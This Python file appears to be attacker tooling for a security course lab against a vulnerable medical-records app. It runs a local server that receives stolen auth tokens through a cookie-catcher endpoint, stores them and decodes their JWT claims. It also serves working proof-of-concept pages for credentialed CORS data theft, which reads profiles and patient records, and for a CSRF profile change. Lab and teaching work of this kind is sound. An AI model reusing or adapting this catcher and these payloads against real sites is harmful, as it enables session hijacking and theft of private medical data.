"""Local-only cookie catcher for the CY-351 vulnerable-branch lab."""
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from urllib.parse import urlparse, parse_qs
import base64
import json

OUT = Path(__file__).with_name("cookie-capture.txt")
LOCAL_TOKEN = Path(__file__).with_name("cookie-capture.local.txt")

class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        targets = {
            "/screenshot/xss": "doctor-dashboard-xss.jpg",
            "/screenshot/csrf": "csrf-cross-origin.jpg",
            "/screenshot/cors": "cors-cross-origin.png",
        }
        if self.path not in targets:
            self.send_error(404)
            return
        body = self.rfile.read(int(self.headers.get("Content-Length", "0")))
        Path(__file__).with_name(targets[self.path]).write_bytes(body)
        self.send_response(201)
        self.end_headers()

    def do_GET(self):
        if self.path == "/cors":
            page = b'''<!doctype html><meta charset="utf-8"><title>Local CORS PoC</title>
<style>body{font:16px/1.5 Arial,sans-serif;margin:32px;color:#17202a}h1{font-size:24px}pre{white-space:pre-wrap;overflow-wrap:anywhere;max-width:900px;background:#f2f5f7;padding:16px;border-radius:8px}</style>
<h1>Local credentialed CORS PoC</h1><pre id="result">Reading authenticated profile and record...</pre>
<script>Promise.all([
fetch("http://localhost:5000/api/users/me",{credentials:"include"}).then(async r=>{let j=await r.json();return "GET /api/users/me HTTP "+r.status+" username="+j.user.username+" role="+j.user.role}),
fetch("http://localhost:5000/api/records/1",{credentials:"include"}).then(async r=>{let j=await r.json();return "GET /api/records/1 HTTP "+r.status+" patient_id="+j.record.patient_id+" internal_notes="+j.record.internal_notes})
]).then(lines=>document.querySelector("#result").textContent=lines.join("\\n")).catch(e=>document.querySelector("#result").textContent=String(e));</script>'''
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(page)))
            self.end_headers()
            self.wfile.write(page)
            return
        if self.path == "/csrf":
            page = b'''<!doctype html><meta charset="utf-8"><title>Local CSRF PoC</title>
<h1>Local cross-origin CSRF PoC</h1><pre id="result">Sending cookie-authenticated profile update...</pre>
<script>fetch("http://localhost:5000/api/users/me",{method:"PUT",credentials:"include",headers:{"Content-Type":"application/json"},body:JSON.stringify({phone:"csrf-proof"})}).then(async r=>{let j=await r.json();document.querySelector("#result").textContent="HTTP "+r.status+" "+j.message+"; phone="+j.user.phone}).catch(e=>document.querySelector("#result").textContent=String(e));</script>'''
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(page)))
            self.end_headers()
            self.wfile.write(page)
            return
        parsed = urlparse(self.path)
        if parsed.path != "/c":
            self.send_error(404)
            return
        values = parse_qs(parsed.query)
        captured = values.get("c", [""])[0]
        if not captured:
            self.send_error(400)
            return
        LOCAL_TOKEN.write_text(captured + "\n", encoding="utf-8")
        claims = {}
        try:
            part = captured.split(".")[1]
            claims = json.loads(base64.urlsafe_b64decode(part + "=" * (-len(part) % 4)))
        except (IndexError, ValueError, json.JSONDecodeError):
            pass
        OUT.write_text(
            f"Local catcher received auth_token; user_id={claims.get('user_id', 'unknown')}; "
            f"role={claims.get('role', 'unknown')}; token value redacted.\n",
            encoding="utf-8",
        )
        self.send_response(204)
        self.end_headers()

    def log_message(self, fmt, *args):
        OUT.open("a", encoding="utf-8").write("HTTP request captured by local catcher.\n")

HTTPServer(("127.0.0.1", 8000), Handler).serve_forever()
